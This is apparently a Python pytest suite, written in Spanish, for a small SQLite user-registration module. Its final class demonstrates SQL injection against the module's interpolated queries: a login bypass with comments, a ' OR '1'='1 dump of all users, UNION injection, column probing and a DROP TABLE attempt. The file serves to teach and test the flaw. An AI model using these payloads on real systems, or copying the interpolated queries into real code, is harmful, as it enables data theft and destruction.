"""Tests para usuarios.py con cobertura >= 80% e inyección SQL."""

import pytest
import sqlite3
from usuarios import conectar, email_valido, registrar, buscar_por_email


class TestEmailValido:
    """Tests para la función email_valido."""

    @pytest.mark.parametrize("email,expected", [
        # Casos positivos (cualquier cosa con @)
        ("user@example.com", True),
        ("a@b.com", True),
        ("test+tag@domain.co.uk", True),
        ("123@456.com", True),
        ("@example.com", True),  # La función solo revisa que haya @
        ("user@", True),  # La función solo revisa que haya @
        
        # Casos negativos (sin @)
        ("userexample.com", False),
        ("", False),
        ("no_arroba", False),
    ])
    def test_email_valido(self, email, expected):
        """Test de validación de email."""
        assert email_valido(email) == expected


class TestConectar:
    """Tests para la función conectar."""

    def test_conectar_memoria(self):
        """Test conexión a base de datos en memoria."""
        con = conectar()
        assert con is not None
        assert isinstance(con, sqlite3.Connection)
        con.close()

    def test_conectar_crea_tabla(self):
        """Test que la tabla usuarios es creada."""
        con = conectar()
        cur = con.execute(
            "SELECT name FROM sqlite_master WHERE type='table' AND name='usuarios'"
        )
        resultado = cur.fetchone()
        assert resultado is not None
        con.close()

    def test_conectar_con_ruta(self, tmp_path):
        """Test conexión a archivo."""
        ruta = tmp_path / "test.db"
        con = conectar(str(ruta))
        assert con is not None
        con.close()
        assert ruta.exists()


class TestRegistrar:
    """Tests para la función registrar."""

    @pytest.fixture
    def con(self):
        """Fixture de conexión a BD en memoria."""
        conexion = conectar()
        yield conexion
        conexion.close()

    @pytest.mark.parametrize("email,nombre,password", [
        ("user1@example.com", "User Uno", "pass123"),
        ("user2@example.com", "User Dos", "secure_pass"),
        ("test@domain.com", "Test User", "123456"),
    ])
    def test_registrar_valido(self, con, email, nombre, password):
        """Test registrar usuarios válidos."""
        registrar(con, email, nombre, password)
        cur = con.execute(
            f"SELECT email, nombre FROM usuarios WHERE email = '{email}'"
        )
        resultado = cur.fetchone()
        assert resultado == (email, nombre)

    def test_registrar_email_invalido(self, con):
        """Test registrar con email inválido lanza ValueError."""
        with pytest.raises(ValueError, match="Email inválido"):
            registrar(con, "invalido", "Nombre", "pass")

    def test_registrar_email_duplicado(self, con):
        """Test registrar email duplicado lanza error."""
        registrar(con, "user@example.com", "Usuario", "pass123")
        with pytest.raises(sqlite3.IntegrityError):
            registrar(con, "user@example.com", "Otro", "pass456")

    def test_registrar_nombres_especiales(self, con):
        """Test registrar con caracteres especiales - demuestra SQL injection."""
        # Nombre con comilla simple causa error SQL (vulnerable a injection)
        # Esto demuestra por qué no se debe interpolar valores en SQL
        with pytest.raises(sqlite3.OperationalError):
            registrar(con, "user@test.com", "O'Brien", "pass")


class TestBuscarPorEmail:
    """Tests para la función buscar_por_email."""

    @pytest.fixture
    def con_con_usuarios(self):
        """Fixture de conexión con datos precargados."""
        conexion = conectar()
        registrar(conexion, "alice@example.com", "Alice", "alice123")
        registrar(conexion, "bob@example.com", "Bob", "bob456")
        yield conexion
        conexion.close()

    def test_buscar_email_existente(self, con_con_usuarios):
        """Test buscar usuario que existe."""
        resultado = buscar_por_email(con_con_usuarios, "alice@example.com")
        assert len(resultado) == 1
        id_usuario, email, nombre = resultado[0]
        assert email == "alice@example.com"
        assert nombre == "Alice"
        assert isinstance(id_usuario, int)

    def test_buscar_email_no_existe(self, con_con_usuarios):
        """Test buscar email que no existe retorna lista vacía."""
        resultado = buscar_por_email(con_con_usuarios, "noexiste@example.com")
        assert resultado == []

    def test_buscar_email_vacio(self, con_con_usuarios):
        """Test buscar con email vacío."""
        resultado = buscar_por_email(con_con_usuarios, "")
        assert resultado == []


class TestInyeccionSQL:
    """Tests que demuestran vulnerabilidades de SQL Injection."""

    @pytest.fixture
    def con(self):
        """Fixture de conexión."""
        conexion = conectar()
        # Registrar usuarios legítimos
        registrar(conexion, "alice@example.com", "Alice", "alice123")
        registrar(conexion, "bob@example.com", "Bob", "bob456")
        yield conexion
        conexion.close()

    def test_inyeccion_sql_comentario(self, con):
        """
        Demostración: Inyección SQL usando comentario SQL.
        
        Payload: admin@test.com' --
        Query resultante: 
            SELECT * FROM usuarios WHERE email = 'admin@test.com' --'
        
        El -- comenta el resto, retornando el primer usuario si existe.
        """
        # Registrar usuario especial
        registrar(con, "admin@test.com", "Admin", "admin_pass")
        
        # Payload SQL injection con comentario
        payload = "admin@test.com' --"
        
        resultado = buscar_por_email(con, payload)
        
        # La inyección permite retornar datos
        assert len(resultado) > 0
        assert resultado[0][1] == "admin@test.com"

    def test_inyeccion_sql_or_siempre_verdadero(self, con):
        """
        Demostración: Inyección SQL con OR siempre verdadero.
        
        Payload: ' OR '1'='1
        Query resultante:
            SELECT * FROM usuarios WHERE email = '' OR '1'='1'
        
        Retorna TODOS los usuarios porque '1'='1' siempre es verdadero.
        """
        # Payload SQL injection
        payload = "' OR '1'='1"
        
        resultado = buscar_por_email(con, payload)
        
        # La vulnerabilidad retorna TODOS los usuarios
        assert len(resultado) == 2
        emails = [row[1] for row in resultado]
        assert "alice@example.com" in emails
        assert "bob@example.com" in emails

    def test_inyeccion_sql_union(self, con):
        """
        Demostración: Inyección SQL con UNION.
        
        Payload: ' UNION SELECT 1, 'hacked', 'hacker
        Permite obtener datos de otras fuentes.
        """
        payload = "' UNION SELECT 1, 'hacked@evil.com', 'Hacker"
        
        resultado = buscar_por_email(con, payload)
        
        # La inyección permite retornar datos manipulados
        assert len(resultado) > 0
        # Verificar que al menos uno de los resultados es de nuestra inyección
        emails_resultado = [row[1] for row in resultado]
        assert any("hacked" in email for email in emails_resultado)

    def test_inyeccion_sql_bypass_login(self, con):
        """
        Demostración: Bypass de autenticación.
        
        Payload: admin' --
        Permite loguear como admin sin saber la contraseña.
        """
        registrar(con, "admin@app.com", "Admin User", "real_password")
        
        # Payload para bypass
        payload = "admin@app.com' --"
        
        resultado = buscar_por_email(con, payload)
        
        # La inyección permite encontrar al admin
        assert len(resultado) > 0
        assert resultado[0][1] == "admin@app.com"
        # Nota: La contraseña NO se retorna en buscar_por_email, 
        # pero en un login real podría validarse contra cualquier contraseña

    def test_inyeccion_sql_detectar_cantidad_columnas(self, con):
        """
        Demostración: Detectar estructura de tabla.
        
        Los atacantes usan UNION para detectar cuántas columnas tiene la tabla.
        """
        # Este payload intenta agregar columnas hasta que coincidan
        payload = "' UNION SELECT NULL, NULL, NULL --"
        
        resultado = buscar_por_email(con, payload)
        
        # Si la query no falla, significa que la estructura fue detectada
        assert isinstance(resultado, list)

    def test_inyeccion_sql_registrar_drop(self, con):
        """
        Demostración: Intentar DROP TABLE en registrar.
        
        Payload: test@evil.com', 'Admin', 'x'); DROP TABLE usuarios; --
        
        Nota: SQLite solo ejecuta una statement por execute(), 
        pero otros SGBD son vulnerables a multiple statement injection.
        """
        # Este payload intentaría eliminar la tabla
        # En SQLite genera un error de sintaxis
        
        email = "test@evil.com', 'Admin', 'x'); DROP TABLE usuarios; --"
        nombre = "Hacker"
        password = "malicious"
        
        # Dependiendo del SGBD, esto podría eliminar la tabla
        # En SQLite genera un error de programación
        with pytest.raises((sqlite3.OperationalError, sqlite3.ProgrammingError, ValueError)):
            registrar(con, email, nombre, password)
